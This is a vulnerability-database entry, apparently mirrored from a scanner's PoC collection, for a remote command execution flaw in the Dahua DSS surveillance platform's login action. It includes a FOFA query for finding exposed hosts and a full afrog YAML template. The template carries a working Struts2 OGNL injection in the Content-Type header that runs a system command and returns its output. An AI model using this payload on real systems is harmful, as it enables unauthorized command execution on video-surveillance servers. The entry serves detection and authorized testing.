---
title: 'dahua-dss-login-action-rce: 大华DSS Digital Surveillance System系统login_login.action存在远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: 大华
product: 大华DSS Digital Surveillance System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-dss-login-action-rce.yaml
biupoc_url: https://poc.biu.life/ti/22uS-q-RP94YMTjGRqUMjEYUEL3QFQXQbjrjuv4u5YKhCFVs_pCM-B3EzHEQ8eKEuNJwUVI7I8d82FedYT1-l5fhcHa83eYNiMOmyXXjswQ13hQyiZiJFElBxxrGfw8fKDUdMxeLziTLr1B35GG7HxRFRL_dPBHaZ9cev1QPSwbPKdweXeBk2ko
references:
- https://github.com/watermelonxz/poc/tree/main/10_%E5%A4%A7%E5%8D%8EDSS%20Digital%20Surveillance%20System%E7%B3%BB%E7%BB%9Flogin_login.action%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8EDSS%E5%9F%8E%E5%B8%82%E5%AE%89%E9%98%B2%E7%9B%91%E6%8E%A7%E5%B9%B3%E5%8F%B0Struct2-045%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2849819.html
- https://blog.csdn.net/jjjj1029056414/article/details/134899127
- https://github.com/MInggongK/dahuaExploitGUI
- https://nebula.wiki/%E6%BC%8F%E6%B4%9E%E5%BA%93/AC/%E5%A4%A7%E5%8D%8E
- https://cn-sec.com/archives/2302641.html
- https://github.com/adysec/POC/blob/main/wpoc/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8EDSS%E5%9F%8E%E5%B8%82%E5%AE%89%E9%98%B2%E7%9B%91%E6%8E%A7%E5%B9%B3%E5%8F%B0login_init.action%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8Struct2-045%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
---

# dahua-dss-login-action-rce: 大华DSS Digital Surveillance System系统login_login.action存在远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/22uS-q-RP94YMTjGRqUMjEYUEL3QFQXQbjrjuv4u5YKhCFVs_pCM-B3EzHEQ8eKEuNJwUVI7I8d82FedYT1-l5fhcHa83eYNiMOmyXXjswQ13hQyiZiJFElBxxrGfw8fKDUdMxeLziTLr1B35GG7HxRFRL_dPBHaZ9cev1QPSwbPKdweXeBk2ko) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：大华DSS Digital Surveillance System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

大华DSS Digital Surveillance System系统fofa: app="dahua-DSS"

## PoC

```yaml
id: dahua-dss-login-action-rce

info:
  name: 大华DSS Digital Surveillance System系统login_login.action存在远程命令执行漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |-
    大华DSS Digital Surveillance System系统
    fofa: app="dahua-DSS"
  reference:
    - https://mp.weixin.qq.com/s/etMKbu0BGsCh-PniyFllgw
  tags: dahua,rce
  created: 2024/03/29

rules:
  r0:
    request:
      method: POST
      path: /admin/login_login.action
      headers:
        Content-Type: "%{(#nike='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess?(#_memberAccess=#dm):((#container=#context['com.opensymphony.xwork2.ActionContext.container']).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear()).(#context.setMemberAccess(#dm)))).(#cmd='id').(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win'))).(#cmds=(#iswin?{'cmd.exe','/c',#cmd}:{'/bin/bash','-c',#cmd})).(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start()).(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream())).(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}"
    expression: response.status == 200 && "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_dahua-dss-login-action-rce-大华dss-digital-surveillance-system系统login-login-action存在远程命令执行漏洞.yaml`](../../pocs/2025/2025_dahua-dss-login-action-rce-大华dss-digital-surveillance-system系统login-login-action存在远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-dss-login-action-rce.yaml
- https://github.com/watermelonxz/poc/tree/main/10_%E5%A4%A7%E5%8D%8EDSS%20Digital%20Surveillance%20System%E7%B3%BB%E7%BB%9Flogin_login.action%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8EDSS%E5%9F%8E%E5%B8%82%E5%AE%89%E9%98%B2%E7%9B%91%E6%8E%A7%E5%B9%B3%E5%8F%B0Struct2-045%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2849819.html
- https://blog.csdn.net/jjjj1029056414/article/details/134899127
- https://github.com/MInggongK/dahuaExploitGUI
- https://nebula.wiki/%E6%BC%8F%E6%B4%9E%E5%BA%93/AC/%E5%A4%A7%E5%8D%8E
- https://cn-sec.com/archives/2302641.html
- https://github.com/adysec/POC/blob/main/wpoc/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8EDSS%E5%9F%8E%E5%B8%82%E5%AE%89%E9%98%B2%E7%9B%91%E6%8E%A7%E5%B9%B3%E5%8F%B0login_init.action%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8Struct2-045%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
